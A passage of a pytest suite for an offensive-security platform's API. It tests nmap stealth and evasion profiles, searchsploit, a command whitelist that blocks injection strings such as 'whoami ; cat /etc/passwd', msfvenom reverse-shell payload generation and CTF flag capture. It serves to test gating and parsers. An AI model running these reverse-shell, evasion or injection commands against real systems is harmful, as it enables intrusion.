import json
import shutil
import pytest
from fastapi.testclient import TestClient
from app.main import app
from app.core.exec_gate import validate_exec_request, ExecRequest, RiskClass
from app.api.red_team import NMAP_PROFILES, parse_nmap_xml, parse_nmap_ports
from app.services.process_manager_service import list_active_processes, get_process_status, get_dashboard

@pytest.fixture
def auth_client(admin_token, monkeypatch, tmp_path):
    from app.db import models
    from app.db.session import SessionLocal

    monkeypatch.setenv("AEGISCORE_EVIDENCE_LOG_DIR", str(tmp_path / "evidence_logs"))
    db = SessionLocal()
    try:
        admin = db.query(models.User).filter(models.User.username == "admin").first()
        if admin:
            if not db.query(models.OrganizationMembership).filter(
                models.OrganizationMembership.user_id == admin.id,
                models.OrganizationMembership.organization_id == models.LEGACY_ORG_ID,
            ).first():
                db.add(models.OrganizationMembership(
                    user_id=admin.id,
                    organization_id=models.LEGACY_ORG_ID,
                    role="owner",
                    status="active",
                ))
            if not db.query(models.WorkspaceMembership).filter(
                models.WorkspaceMembership.user_id == admin.id,
                models.WorkspaceMembership.workspace_id == models.LEGACY_WS_ID,
            ).first():
                db.add(models.WorkspaceMembership(
                    user_id=admin.id,
                    workspace_id=models.LEGACY_WS_ID,
                    role="lead",
                ))
            db.commit()
    finally:
        db.close()

    return TestClient(app, headers={
        "Authorization": f"Bearer {admin_token}",
        "X-Organization-ID": models.LEGACY_ORG_ID,
        "X-Workspace-ID": models.LEGACY_WS_ID,
    })

def test_nmap_all_profiles_pass_exec_gate():
    """Verify all 7 Recon scan profiles pass exec_gate validation without GateDenied."""
    for profile_name, cmd in NMAP_PROFILES.items():
        full_cmd = cmd + ["127.0.0.1", "-oX", "-"]
        req = ExecRequest(
            argv=full_cmd,
            user="test_admin",
            source="recon",
            target="127.0.0.1"
        )
        validated = validate_exec_request(req)
        assert validated.tool == "nmap"
        assert validated.argv[0] == "nmap"

def test_nmap_stealth_and_evasion_specific_flags():
    """Ensure specific flags --source-port, -mtu, --badsum, and -D are validated."""
    # Stealth profile
    req_stealth = ExecRequest(
        argv=["nmap", "-sS", "-T2", "-f", "--source-port", "53", "--open", "127.0.0.1", "-oX", "-"],
        user="test_admin", source="recon", target="127.0.0.1"
    )
    v_stealth = validate_exec_request(req_stealth)
    assert "--source-port" in v_stealth.argv

    # Evasion profile
    req_evasion = ExecRequest(
        argv=["nmap", "-f", "-mtu", "24", "-D", "RND:10", "--badsum", "-T2", "127.0.0.1", "-oX", "-"],
        user="test_admin", source="recon", target="127.0.0.1"
    )
    v_evasion = validate_exec_request(req_evasion)
    assert "-mtu" in v_evasion.argv
    assert "--badsum" in v_evasion.argv

def test_searchsploit_exec_gate_and_endpoint(auth_client, monkeypatch):
    """Ensure searchsploit passes gate validation and endpoint handles queries."""
    if shutil.which("searchsploit") is None:
        monkeypatch.setattr("shutil.which", lambda name, *a, **kw: f"/usr/bin/{name}")

        async def _fake_searchsploit(argv, **kwargs):
            return {
                "status": "success",
                "output": json.dumps({
                    "SEARCH": "vsftpd 2.3.4",
                    "RESULTS_EXPLOIT": [
                        {"Title": "vsftpd 2.3.4 - Backdoor Command Execution", "EDB-ID": "17491"}
                    ],
                }),
                "returncode": 0,
            }

        monkeypatch.setattr("app.api.red_team.gated_kali", _fake_searchsploit)

    req = ExecRequest(
        argv=["searchsploit", "--json", "vsftpd 2.3.4"],
        user="test_admin", source="exploitdb"
    )
    validated = validate_exec_request(req)
    assert validated.tool == "searchsploit"
    assert validated.risk == RiskClass.SAFE_READ

    # Empty query handling in API endpoint
    resp_empty = auth_client.post("/api/v1/red/searchsploit?query=")
    assert resp_empty.status_code == 200
    empty_data = resp_empty.json()
    assert empty_data.get("status") == "success"
    parsed_empty = json.loads(empty_data["output"])
    assert parsed_empty.get("RESULTS_EXPLOIT") == []

    # Real query handling
    resp = auth_client.post("/api/v1/red/searchsploit?query=vsftpd%202.3.4")
    assert resp.status_code == 200
    res_data = resp.json()
    assert "output" in res_data
    parsed = json.loads(res_data["output"])
    results = parsed.get("RESULTS_EXPLOIT", [])
    assert len(results) > 0
    assert any("17491" in (r.get("EDB-ID") or "") for r in results)

def test_exploit_status_endpoint(auth_client):
    """Verify /api/v1/red/exploit/status returns local ExploitDB and searchsploit health status."""
    resp = auth_client.get("/api/v1/red/exploit/status")
    assert resp.status_code == 200
    data = resp.json()
    assert "status" in data
    assert "installed" in data
    assert "searchsploit_path" in data
    assert isinstance(data["installed"], bool)

def test_terminal_exec_security_and_execution(auth_client):
    """Test terminal execution, metacharacter blocking, and command whitelisting."""
    # Whitelisted safe command
    resp_whoami = auth_client.post("/api/v1/terminal/exec", json={"command": "whoami"})
    assert resp_whoami.status_code == 200
    assert resp_whoami.json().get("status") in ("success", "partial")

    # Command injection attempt (metacharacter rejection)
    resp_inject = auth_client.post("/api/v1/terminal/exec", json={"command": "whoami ; cat /etc/passwd"})
    assert resp_inject.status_code == 200
    data_inject = resp_inject.json()
    assert data_inject.get("status") == "blocked"
    assert "metacharacters" in data_inject.get("output", "")

    # Non-whitelisted binary
    resp_bad = auth_client.post("/api/v1/terminal/exec", json={"command": "unauthorized_evil_binary --flag"})
    assert resp_bad.status_code == 200
    data_bad = resp_bad.json()
    assert data_bad.get("status") == "blocked"
    assert "non autorisée" in data_bad.get("output", "")

def test_process_manager_observability(auth_client):
    """Test process manager list, status lookup, and dashboard endpoints."""
    from app.db import models
    from app.services import process_manager_service as pms

    org_id, ws_id = models.LEGACY_ORG_ID, models.LEGACY_WS_ID
    pms.register_process(998877, "nmap -sV 127.0.0.1", organization_id=org_id, workspace_id=ws_id)
    try:
        # Direct service tests (strictly tenant-scoped, no host psutil fallback)
        procs = list_active_processes(organization_id=org_id, workspace_id=ws_id)
        assert isinstance(procs, list)
        assert len(procs) > 0
        p0 = procs[0]
        assert "pid" in p0
        assert "status" in p0
        assert "command" in p0

        # Status check for existing managed process
        stat = get_process_status(p0["pid"], organization_id=org_id, workspace_id=ws_id)
        assert stat is not None
        assert stat["pid"] == p0["pid"]

        # Dashboard aggregation
        dash = get_dashboard(organization_id=org_id, workspace_id=ws_id)
        assert dash["total"] >= len(procs)
        assert dash["running"] >= 0

        # API endpoints
        resp_list = auth_client.get("/api/v1/processes/list")
        assert resp_list.status_code == 200
        data_list = resp_list.json()
        assert "processes" in data_list
        assert data_list["count"] == len(data_list["processes"])

        resp_dash = auth_client.get("/api/v1/processes/dashboard")
        assert resp_dash.status_code == 200
        assert resp_dash.json().get("total", 0) > 0
    finally:
        pms.cleanup_process(998877, organization_id=org_id, workspace_id=ws_id)

def test_parse_nmap_xml_and_plaintext():
    """Verify Nmap XML parser resilience against leading noise and plaintext fallback."""
    sample_xml = """Starting Nmap 7.94 ( https://nmap.org ) at 2026-10-05 09:00 UTC
<?xml version="1.0" encoding="UTF-8"?>
<nmaprun scanner="nmap" version="7.94">
<host>
<status state="up"/>
<address addr="127.0.0.1" addrtype="ipv4"/>
<ports>
<port protocol="tcp" portid="22"><state state="open"/><service name="ssh" product="OpenSSH" version="9.2p1"/></port>
<port protocol="tcp" portid="80"><state state="open"/><service name="http" product="Apache" version="2.4.57"/></port>
</ports>
</host>
</nmaprun>
POST-SCAN NOTICE
"""
    ports, vulns = parse_nmap_xml(sample_xml)
    assert len(ports) == 2
    assert ports[0]["port"] == 22
    assert ports[0]["service"] == "ssh"
    assert ports[1]["port"] == 80
    assert ports[1]["service"] == "http"

    # Plaintext fallback parser
    sample_text = """
PORT     STATE SERVICE VERSION
21/tcp   open  ftp     vsftpd 2.3.4
8080/tcp open  http-proxy
"""
    fallback_ports = parse_nmap_ports(sample_text)
    assert len(fallback_ports) == 2
    assert fallback_ports[0]["port"] == 21
    assert fallback_ports[0]["service"] == "ftp"
    assert fallback_ports[1]["port"] == 8080

def test_recon_scan_xml_with_vulnerabilities():
    """Verify parse_nmap_xml correctly extracts CVEs and script vulnerability output."""
    xml_with_vuln = """<?xml version="1.0" encoding="UTF-8"?>
<nmaprun scanner="nmap" version="7.94">
<host>
<status state="up"/>
<address addr="10.10.10.100" addrtype="ipv4"/>
<ports>
<port protocol="tcp" portid="8080">
  <state state="open"/>
  <service name="http-proxy" product="Apache Tomcat" version="8.5.19"/>
  <script id="http-vuln-cve2017-12615" output="Vulnerable to CVE-2017-12615 remote code execution via PUT method"/>
</port>
</ports>
</host>
</nmaprun>
"""
    ports, vulns = parse_nmap_xml(xml_with_vuln)
    assert len(ports) == 1
    assert ports[0]["port"] == 8080
    assert ports[0]["service"] == "http-proxy"
    assert len(vulns) == 1
    assert vulns[0]["cve"] == "CVE-2017-12615"
    assert vulns[0]["severity"] == "high"
    assert "CVE-2017-12615" in vulns[0]["description"]

    # Verify empty/closed host handling
    empty_ports, empty_vulns = parse_nmap_xml("")
    assert empty_ports == []
    assert empty_vulns == []

def test_recon_nmap_endpoint_response_structure(auth_client, monkeypatch):
    """Verify /api/v1/red/nmap returns complete serialized dictionary with ports and vulns, not empty object."""
    mock_xml = """<?xml version="1.0" encoding="UTF-8"?>
<nmaprun scanner="nmap" version="7.94">
<host><status state="up"/><address addr="127.0.0.1" addrtype="ipv4"/>
<ports>
<port protocol="tcp" portid="80"><state state="open"/><service name="http" product="Apache" version="2.4"/></port>
</ports></host></nmaprun>"""
    async def fake_gated(argv, **kwargs):
        return {"status": "success", "output": mock_xml, "command": " ".join(argv), "elapsed": 1}
    monkeypatch.setattr("app.api.red_team.gated_kali", fake_gated)

    resp = auth_client.post("/api/v1/red/nmap", json={"target": "127.0.0.1", "scan_type": "quick"})
    assert resp.status_code == 200, resp.text
    data = resp.json()
    assert isinstance(data, dict)
    assert "target" in data
    assert data["target"] == "127.0.0.1"
    assert "scan_type" in data
    assert data["scan_type"] == "quick"
    assert "ports" in data
    assert isinstance(data["ports"], list)
    assert len(data["ports"]) == 1
    assert data["ports"][0]["port"] == 80
    assert "vulnerabilities" in data
    assert isinstance(data["vulnerabilities"], list)
    assert "status" in data
    assert "elapsed" in data
    assert "output" in data
    assert "id" in data

def test_recon_loot_capture_and_listing(auth_client):
    """Verify /api/v1/red/capture records cryptographic HMAC proof and /api/v1/red/loot lists captured loot."""
    # 1. Capture root flag
    capture_payload = {
        "target": "10.10.10.200",
        "user": "root",
        "flag": "flag{synthetic_root_secret_99}"
    }
    resp = auth_client.post("/api/v1/red/capture", json=capture_payload)
    assert resp.status_code == 200, resp.text
    data = resp.json()
    assert data["status"] == "success"
    assert data["points"] == 100
    assert "proof" in data
    assert len(data["proof"]) == 64  # sha256 hex string

    # 2. Capture user flag
    user_payload = {
        "target": "10.10.10.200",
        "user": "user",
        "flag": "flag{synthetic_user_secret_55}"
    }
    resp_user = auth_client.post("/api/v1/red/capture", json=user_payload)
    assert resp_user.status_code == 200
    assert resp_user.json()["points"] == 25

    # 3. Retrieve captured loot list
    loot_resp = auth_client.get("/api/v1/red/loot")
    assert loot_resp.status_code == 200, loot_resp.text
    loot_items = loot_resp.json()
    assert isinstance(loot_items, list)
    matching = [l for l in loot_items if l.get("target") == "10.10.10.200"]
    assert len(matching) >= 2
    types = {m["flag_type"] for m in matching}
    assert "root" in types
    assert "user" in types

def test_tool_library_status_endpoint(auth_client):
    """Verify /api/v1/red/tools/status returns live status map of registered tools."""
    resp = auth_client.get("/api/v1/red/tools/status")
    assert resp.status_code == 200, resp.text
    data = resp.json()
    assert "tools" in data
    assert "total" in data
    assert "available_count" in data
    assert data["total"] > 30
    assert 0 <= data["available_count"] <= data["total"]

    tools = data["tools"]
    for core_tool in ["nmap", "curl"]:
        assert core_tool in tools
        assert "available" in tools[core_tool]
        assert "path" in tools[core_tool]

def test_tool_library_check_endpoint(auth_client):
    """Verify /api/v1/red/tools/check accurately verifies individual binaries."""
    # 1. Existing tool
    resp_curl = auth_client.post("/api/v1/red/tools/check", json={"tool": "curl"})
    assert resp_curl.status_code == 200, resp_curl.text
    data_curl = resp_curl.json()
    assert data_curl["tool"] == "curl"
    assert data_curl["available"] is True
    assert data_curl["path"] is not None

    # 2. Non-existent tool
    resp_fake = auth_client.post("/api/v1/red/tools/check", json={"tool": "non_existent_binary_xyz_123"})
    assert resp_fake.status_code == 200, resp_fake.text
    data_fake = resp_fake.json()
    assert data_fake["available"] is False
    assert data_fake["path"] is None

def test_terminal_commands_catalog_endpoint(auth_client):
    """Verify /api/v1/terminal/commands returns categorized allowlist catalog."""
    resp = auth_client.get("/api/v1/terminal/commands")
    assert resp.status_code == 200, resp.text
    data = resp.json()
    assert "commands" in data
    assert "categories" in data
    assert "total" in data
    assert data["total"] >= 50
    assert len(data["commands"]) == data["total"]

    # Verify essential security tools are cataloged
    for tool in ["nmap", "curl", "sqlmap", "strings", "exiftool", "whoami"]:
        assert tool in data["commands"]

    # Verify category structure
    cats = data["categories"]
    assert "Reconnaissance" in cats
    assert "Exploitation" in cats
    assert "Utility" in cats
    assert "nmap" in cats["Reconnaissance"]
    assert "sqlmap" in cats["Exploitation"]

def test_terminal_history_audit_endpoint(auth_client):
    """Verify execution tracking and /api/v1/terminal/history audit log retrieval."""
    # 1. Execute safe command
    exec_resp = auth_client.post("/api/v1/terminal/exec", json={"command": "whoami"})
    assert exec_resp.status_code == 200
    exec_data = exec_resp.json()
    assert "timestamp" in exec_data
    assert exec_data.get("command") == "whoami"

    # 2. Execute blocked metacharacter injection
    blocked_resp = auth_client.post("/api/v1/terminal/exec", json={"command": "whoami ; id"})
    assert blocked_resp.status_code == 200
    assert blocked_resp.json().get("status") == "blocked"

    # 3. Fetch audit history
    hist_resp = auth_client.get("/api/v1/terminal/history?limit=10")
    assert hist_resp.status_code == 200, hist_resp.text
    hist_data = hist_resp.json()
    assert "history" in hist_data
    assert "total" in hist_data
    assert len(hist_data["history"]) >= 2

    # Verify logged actions contain command, status, timestamp
    commands_in_hist = [h["command"] for h in hist_data["history"]]
    assert "whoami" in commands_in_hist
    assert "whoami ; id" in commands_in_hist

    # Find the blocked entry and verify status
    blocked_entry = next(h for h in hist_data["history"] if h["command"] == "whoami ; id")
    assert blocked_entry["status"] == "blocked"
    assert blocked_entry["timestamp"] is not None

def test_payload_forge_status_and_generation(auth_client, monkeypatch):
    """Verify /api/v1/red/payload/status and /api/v1/red/msfvenom endpoints."""
    # 1. Payload status check
    status_resp = auth_client.get("/api/v1/red/payload/status")
    assert status_resp.status_code == 200
    status_data = status_resp.json()
    assert "installed" in status_data
    assert "status" in status_data
    assert "architectures" in status_data
    assert "formats" in status_data
    assert "x64" in status_data["architectures"]
    assert "elf" in status_data["formats"]

    # 2. Syntax-only / dry-run generation when msfvenom is absent
    payload_body = {
        "payload_type": "linux/x64/shell_reverse_tcp",
        "lhost": "192.168.1.100",
        "lport": "4444",
        "format": "elf"
    }
    gen_resp = auth_client.post("/api/v1/red/msfvenom", json=payload_body)
    assert gen_resp.status_code == 200
    gen_data = gen_resp.json()
    assert "command" in gen_data
    assert "msfvenom -p linux/x64/shell_reverse_tcp LHOST=192.168.1.100 LPORT=4444 -f elf" in gen_data["command"]
    assert "status" in gen_data
    assert gen_data["status"] in ("syntax_only", "success", "partial")

    # 3. Simulated execution when msfvenom is present
    monkeypatch.setattr("shutil.which", lambda binary: "/usr/bin/msfvenom" if binary == "msfvenom" else None)
    async def mock_exec_gate(req):
        return {"stdout": "[+] Simulated ELF payload generated (size 250 bytes)", "returncode": 0, "status": "success"}
    monkeypatch.setattr("app.core.exec_gate.exec_gate", mock_exec_gate)

    sim_resp = auth_client.post("/api/v1/red/msfvenom", json=payload_body)
    assert sim_resp.status_code == 200
    sim_data = sim_resp.json()
    assert sim_data["status"] == "success"
    assert sim_data["installed"] is True
    assert "Simulated ELF" in sim_data["output"]

def test_ghidra_re_engine_and_binary_analysis(auth_client):
    """Verify Tool 6 (Ghidra RE Lab): /status, /list-functions, /disassemble, /decompile, /list-strings."""
    # 1. Status endpoint
    status_resp = auth_client.get("/api/v1/ghidra/status")
    assert status_resp.status_code == 200
    status_data = status_resp.json()
    assert status_data["status"] == "ready"
    assert status_data["engine"] in ("ghidra", "binutils")
    assert status_data["binutils_available"] is True
    assert status_data["tools"]["objdump"] is True
    assert status_data["tools"]["nm"] is True
    assert status_data["sample_target"] == "/tmp/sample_crackme.elf"

    sample_path = "/tmp/sample_crackme.elf"

    # 2. List functions
    funcs_resp = auth_client.post("/api/v1/ghidra/list-functions", json={"binary_path": sample_path})
    assert funcs_resp.status_code == 200
    funcs_data = funcs_resp.json()
    assert isinstance(funcs_data, list)
    func_names = [f["name"] for f in funcs_data]
    assert "verify_key" in func_names
    assert "main" in func_names

    # 3. Disassemble specific function
    disasm_resp = auth_client.post("/api/v1/ghidra/disassemble", json={
        "binary_path": sample_path,
        "function_name": "verify_key"
    })
    assert disasm_resp.status_code == 200
    disasm_data = disasm_resp.json()
    assert isinstance(disasm_data, list)
    assert len(disasm_data) > 0
    mnemonics = [ins["mnemonic"] for ins in disasm_data]
    assert "push" in mnemonics
    assert "mov" in mnemonics

    # 4. Decompile function
    decomp_resp = auth_client.post("/api/v1/ghidra/decompile", json={
        "binary_path": sample_path,
        "function_name": "verify_key"
    })
    assert decomp_resp.status_code == 200
    decomp_data = decomp_resp.json()
    decomp_text = decomp_data.get("decompiled") if isinstance(decomp_data, dict) else decomp_data
    assert "verify_key" in decomp_text

    # 5. Extract strings
    strings_resp = auth_client.post("/api/v1/ghidra/list-strings", json={"binary_path": sample_path})
    assert strings_resp.status_code == 200
    strings_data = strings_resp.json()
    assert isinstance(strings_data, list)
    string_values = [s["value"] for s in strings_data]
    assert any("FLAG{ghidra_re_master_2026}" in val for val in string_values)

    # 6. List segments
    segs_resp = auth_client.post("/api/v1/ghidra/list-segments", json={"binary_path": sample_path})
    assert segs_resp.status_code == 200
    segs_data = segs_resp.json()
    assert isinstance(segs_data, list)
    seg_names = [s["name"] for s in segs_data]
    assert any(".text" in name for name in seg_names)

    # 7. Cross-references (Xrefs)
    xrefs_resp = auth_client.post("/api/v1/ghidra/xrefs", json={
        "binary_path": sample_path,
        "address": "402034"
    })
    assert xrefs_resp.status_code == 200
    xrefs_data = xrefs_resp.json()
    assert "references_to" in xrefs_data

def test_loot_capture_and_stats(auth_client):
    """Verify Tool 7 (Capture Loot): /capture flag submission and /loot/stats aggregation."""
    # 1. Capture user flag
    cap_user = auth_client.post("/api/v1/red/capture", json={
        "target": "10.10.11.88",
        "user": "user",
        "flag": "HTB{user_access_token_8899}"
    })
    assert cap_user.status_code == 200
    user_res = cap_user.json()
    assert user_res["status"] == "success"
    assert "USER Flag Captured" in user_res["message"]
    assert "proof" in user_res
    assert len(user_res["proof"]) == 64  # SHA256 hex string
    assert user_res["points"] == 25

    # 2. Capture root flag
    cap_root = auth_client.post("/api/v1/red/capture", json={
        "target": "10.10.11.88",
        "user": "root",
        "flag": "HTB{root_dominance_token_9900}"
    })
    assert cap_root.status_code == 200
    root_res = cap_root.json()
    assert root_res["points"] == 100
    assert len(root_res["proof"]) == 64

    # 3. Retrieve stats
    stats_resp = auth_client.get("/api/v1/red/loot/stats")
    assert stats_resp.status_code == 200
    stats_data = stats_resp.json()
    assert stats_data["total_loot"] >= 2
    assert stats_data["total_points"] >= 125
    assert stats_data["user_flags"] >= 1
    assert stats_data["root_flags"] >= 1
    assert "10.10.11.88" in stats_data["unique_targets"]
    assert stats_data["rank"] in ("Novice Scout", "Apprentice Specialist", "Field Operator", "Elite Breaker", "Apex Dominator")

def test_loot_cryptographic_verification(auth_client):
    """Verify Tool 7 (Capture Loot): Cryptographic HMAC-SHA256 proof validation."""
    # Submit fresh loot
    target = "10.10.12.99"
    flag = "THM{cryptographic_loot_verification_2026}"
    cap_resp = auth_client.post("/api/v1/red/capture", json={
        "target": target,
        "user": "user",
        "flag": flag
    })
    assert cap_resp.status_code == 200
    proof = cap_resp.json()["proof"]

    # Verify with genuine proof
    verify_resp = auth_client.post("/api/v1/red/loot/verify", json={
        "target": target,
        "flag": flag,
        "proof": proof
    })
    assert verify_resp.status_code == 200
    verify_data = verify_resp.json()
    assert verify_data["valid"] is True
    assert "verified and authentic" in verify_data["message"]

    # Verify with forged / tampered proof
    tampered_proof = proof[:-4] + "dead"
    tampered_resp = auth_client.post("/api/v1/red/loot/verify", json={
        "target": target,
        "flag": flag,
        "proof": tampered_proof
    })
    assert tampered_resp.status_code == 200
    tampered_data = tampered_resp.json()
    assert tampered_data["valid"] is False
    assert "mismatch" in tampered_data["message"]

def test_loot_export_and_deletion(auth_client):
    """Verify Tool 7 (Capture Loot): JSON/Markdown reports and record deletion."""
    # 0. Populate a capture entry for this test
    cap_resp = auth_client.post("/api/v1/red/capture", json={
        "target": "10.10.13.77",
        "user": "root",
        "flag": "HTB{export_test_flag_12345}"
    })
    assert cap_resp.status_code == 200

    # 1. Export JSON
    json_resp = auth_client.get("/api/v1/red/loot/export?format=json")
    assert json_resp.status_code == 200
    json_data = json_resp.json()
    assert json_data["status"] == "success"
    assert "loot" in json_data
    assert isinstance(json_data["loot"], list)
    assert len(json_data["loot"]) > 0

    target_loot_id = json_data["loot"][0]["id"]

    # 2. Export Markdown
    md_resp = auth_client.get("/api/v1/red/loot/export?format=markdown")
    assert md_resp.status_code == 200
    assert "text/markdown" in md_resp.headers.get("content-type", "")
    assert "# Tactical Loot & Flag Capture Engagement Report" in md_resp.text
    assert "| Target | Access Level |" in md_resp.text

    # 3. Delete loot item
    del_resp = auth_client.delete(f"/api/v1/red/loot/{target_loot_id}")
    assert del_resp.status_code == 200
    del_data = del_resp.json()
    assert del_data["status"] == "success"
    assert del_data["deleted_id"] == target_loot_id

    # Confirm 404 on re-delete
    del_404 = auth_client.delete(f"/api/v1/red/loot/{target_loot_id}")
    assert del_404.status_code == 404

def test_bug_bounty_status_and_phases_endpoints(auth_client):
    """Verify Tool 8 (Bug Bounty): /bugbounty/status and /bugbounty/phases."""
    # 1. Status endpoint
    status_resp = auth_client.get("/api/v1/bugbounty/status")
    assert status_resp.status_code == 200
    status_data = status_resp.json()
    assert status_data["status"] == "ready"
    assert "tools" in status_data
    assert status_data["tools"]["nmap"] is True
    assert status_data["tools"]["curl"] is True
    assert status_data["available_tools_count"] >= 3
    assert status_data["phases_count"] == 6

    # 2. Phases endpoint
    phases_resp = auth_client.get("/api/v1/bugbounty/phases")
    assert phases_resp.status_code == 200
    phases_data = phases_resp.json()
    assert "phases" in phases_data
    phase_names = [p["name"] for p in phases_data["phases"]]
    assert "recon" in phase_names
    assert "http" in phase_names
    assert "content" in phase_names
    assert "param" in phase_names
    assert "vuln" in phase_names
    assert "osint" in phase_names

def test_bug_bounty_scan_and_export_endpoints(auth_client, monkeypatch):
    """Verify Tool 8 (Bug Bounty): /bugbounty/scan and /bugbounty/export."""
    # 1. Validation rejection on empty target
    empty_resp = auth_client.post("/api/v1/bugbounty/scan", json={"target": ""})
    assert empty_resp.status_code == 400

    # 2. Mock gated_exec for rapid deterministic scan execution
    from app.services.gated_exec import GatedResult
    async def mock_bb_gated_exec(argv, source="bug-bounty", timeout=120):
        cmd_str = " ".join(argv)
        return GatedResult(
            command=cmd_str,
            stdout=f"[+] Mocked probe output for {cmd_str}\nStatus: 200 OK",
            stderr="",
            return_code=0,
            execution_time=0.05
        )
    monkeypatch.setattr("app.services.gated_exec.gated_exec", mock_bb_gated_exec)

    # 3. Launch targeted scan
    scan_resp = auth_client.post("/api/v1/bugbounty/scan", json={
        "target": "scanme.target.lab",
        "phases": "recon,http"
    })
    assert scan_resp.status_code == 200
    scan_data = scan_resp.json()
    assert scan_data["status"] == "complete"
    assert "recon" in scan_data["phases"]
    assert "http" in scan_data["phases"]
    assert len(scan_data["phases"]["recon"]["findings"]) > 0
    assert scan_data["result_count"] > 0

    # 4. Export report to Markdown
    export_md = auth_client.post("/api/v1/bugbounty/export?format=markdown", json={
        "report": scan_data,
        "format": "markdown"
    })
    assert export_md.status_code == 200
    assert "text/markdown" in export_md.headers.get("content-type", "")
    assert "# Bug Bounty Assessment & Vulnerability Audit Report" in export_md.text
    assert "scanme.target.lab" in export_md.text

    # 5. Export report to JSON
    export_json = auth_client.post("/api/v1/bugbounty/export?format=json", json={
        "report": scan_data,
        "format": "json"
    })
    assert export_json.status_code == 200
    export_json_data = export_json.json()
    assert export_json_data["status"] == "success"
    assert export_json_data["report"]["target"] == "scanme.target.lab"

def test_ctf_workflow_categories_and_hints(auth_client):
    """Verify Tool 9 (CTF Workflow): /ctf-workflow/categories, /category/{cat}, and /hint/{cat}."""
    # 1. Categories endpoint
    cats_resp = auth_client.get("/api/v1/ctf-workflow/categories")
    assert cats_resp.status_code == 200
    cats_data = cats_resp.json()
    assert "categories" in cats_data
    categories = cats_data["categories"]
    assert "web" in categories
    assert "pwn" in categories
    assert "rev" in categories
    assert "crypto" in categories
    assert "forensics" in categories
    assert "osint" in categories
    assert "misc" in categories

    # 2. Category detail endpoint
    cat_resp = auth_client.get("/api/v1/ctf-workflow/category/web")
    assert cat_resp.status_code == 200
    cat_info = cat_resp.json()
    assert cat_info["name"] == "Web Exploitation"
    assert "common_tools" in cat_info
    assert "sqlmap" in cat_info["common_tools"]
    assert len(cat_info["checklist"]) > 0
    assert "methodology" in cat_info

    # 3. Hint endpoint
    hint_resp = auth_client.get("/api/v1/ctf-workflow/hint/web?step=0")
    assert hint_resp.status_code == 200
    hint_data = hint_resp.json()
    assert "hint" in hint_data
    assert "Step 1" in hint_data["hint"]

def test_ctf_workflow_detection_and_execution(auth_client, monkeypatch):
    """Verify Tool 9 (CTF Workflow): /ctf-workflow/detect and /ctf-workflow/run."""
    # 1. Category detection
    detect_web = auth_client.post("/api/v1/ctf-workflow/detect", json={"goal": "SQL injection authentication bypass"})
    assert detect_web.status_code == 200
    assert detect_web.json()["category"] == "web"

    detect_pwn = auth_client.post("/api/v1/ctf-workflow/detect", json={"goal": "Buffer overflow and ROP chain shellcode"})
    assert detect_pwn.status_code == 200
    assert detect_pwn.json()["category"] == "pwn"

    detect_crypto = auth_client.post("/api/v1/ctf-workflow/detect", json={"goal": "Crack RSA private key and decrypt ciphertext"})
    assert detect_crypto.status_code == 200
    assert detect_crypto.json()["category"] == "crypto"

    detect_forensics = auth_client.post("/api/v1/ctf-workflow/detect", json={"goal": "Analyze PCAP network dump for credentials"})
    assert detect_forensics.status_code == 200
    assert detect_forensics.json()["category"] == "forensics"

    # 2. Run workflow validation
    empty_resp = auth_client.post("/api/v1/ctf-workflow/run", json={"goal": ""})
    assert empty_resp.status_code == 400

    # 3. Run workflow execution
    from app.services.gated_exec import GatedResult
    async def mock_ctf_gated_exec(argv, source="ctf-workflow", timeout=30):
        return GatedResult(
            command=" ".join(argv),
            stdout="HTTP/1.1 200 OK\nServer: nginx/1.18.0",
            stderr="",
            return_code=0
        )
    monkeypatch.setattr("app.services.gated_exec.gated_exec", mock_ctf_gated_exec)

    run_resp = auth_client.post("/api/v1/ctf-workflow/run", json={
        "goal": "Exploit SQLi on target",
        "target": "http://10.10.10.5",
        "category": "web"
    })
    assert run_resp.status_code == 200
    run_data = run_resp.json()
    assert run_data["category"] == "web"
    assert "info" in run_data
    assert len(run_data["recon_steps"]) > 0
    assert "tactical_recommendations" in run_data

def test_ctf_workflow_status_and_export(auth_client):
    """Verify Tool 9 (CTF Workflow): /ctf-workflow/status and /ctf-workflow/export."""
    # 1. Status endpoint
    status_resp = auth_client.get("/api/v1/ctf-workflow/status")
    assert status_resp.status_code == 200
    status_data = status_resp.json()
    assert status_data["status"] == "ready"
    assert "tools" in status_data
    assert status_data["tools"]["curl"] is True
    assert status_data["available_tools_count"] >= 3
    assert status_data["categories_count"] == 7

    # 2. Markdown export
    sample_playbook = {
        "goal": "Exploit SQLi Login Form",
        "target": "http://victim.lab",
        "category": "web",
        "info": {
            "name": "Web Exploitation",
            "description": "SQL injection and auth bypass",
            "common_tools": ["curl", "sqlmap"],
            "checklist": ["Enumerate login endpoint", "Inject SQL payload"],
            "methodology": "Enumerate -> Test -> Inject -> Extract"
        },
        "recon_steps": [
            {"command": "curl -s -I http://victim.lab", "return_code": 0, "output": "HTTP/1.1 200 OK"}
        ],
        "tactical_recommendations": [
            {"title": "Automated SQLi Probe", "description": "Run sqlmap against forms", "tool": "sqlmap"}
        ]
    }

    export_md = auth_client.post("/api/v1/ctf-workflow/export?format=markdown", json={
        "playbook": sample_playbook,
        "format": "markdown"
    })
    assert export_md.status_code == 200
    assert "text/markdown" in export_md.headers.get("content-type", "")
    assert "# CTF Challenge Playbook & Writeup Template" in export_md.text
    assert "Exploit SQLi Login Form" in export_md.text
    assert "Enumerate login endpoint" in export_md.text

    # 3. JSON export
    export_json = auth_client.post("/api/v1/ctf-workflow/export?format=json", json={
        "playbook": sample_playbook,
        "format": "json"
    })
    assert export_json.status_code == 200
    assert export_json.json()["status"] == "success"


def test_decision_engine_status_and_types(auth_client):
    """Verify Tool 10 (AI Decision Engine): /decision/status and /decision/available-types."""
    # 1. Status endpoint
    resp = auth_client.get("/api/v1/decision/status")
    assert resp.status_code == 200
    data = resp.json()
    assert data["status"] == "operational"
    assert "2.4" in data["engine_version"]
    assert data["heuristics_active"] is True
    assert data["pro_engine_active"] is True
    assert data["signatures_count"] >= 29
    assert data["target_types_count"] >= 11
    assert data["parameter_presets_count"] >= 10
    assert data["attack_chains_count"] >= 7
    assert data["mitre_techniques_mapped"] >= 20

    # 2. Available types endpoint
    types_resp = auth_client.get("/api/v1/decision/available-types")
    assert types_resp.status_code == 200
    types_data = types_resp.json()
    assert "types" in types_data
    assert "web_server" in types_data["types"]
    assert "windows_host" in types_data["types"]
    assert "api" in types_data["types"]


def test_decision_profile_and_complexity(auth_client):
    """Verify Tool 10 (AI Decision Engine): /decision/profile, /recommendations, and /complexity."""
    # 1. Web server profiling
    web_resp = auth_client.post("/api/v1/decision/profile", json={
